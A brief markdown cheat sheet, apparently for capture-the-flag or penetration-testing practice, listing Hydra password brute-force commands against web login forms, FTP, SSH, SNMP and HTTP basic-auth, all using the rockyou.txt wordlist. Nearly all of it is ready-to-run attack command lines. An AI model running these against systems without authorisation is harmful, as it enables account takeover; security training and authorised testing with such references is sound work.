## CheatSheet
https://github.com/A1vinSmith/Hydra-Cheatsheet

### http-post-form
`hydra -l name -P rockyou.txt $ip http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V`

### ftp
`hydra -t 4 -l name -P rockyou.txt -vV $ip ftp`

`-t 4` 4 Number of parallel connections per target

### ssh
`hydra -l molly -P rockyou.txt $ip ssh -V `

### snmp
`hydra -P rockyou.txt -v $ip snmp`

### popup box
`hydra -l bob -P rockyou.txt $ip http-get /protected`

The trick here is to separately set the IP and PATH

### Others
If it's not working, try ZAP, Burp or Wfuzz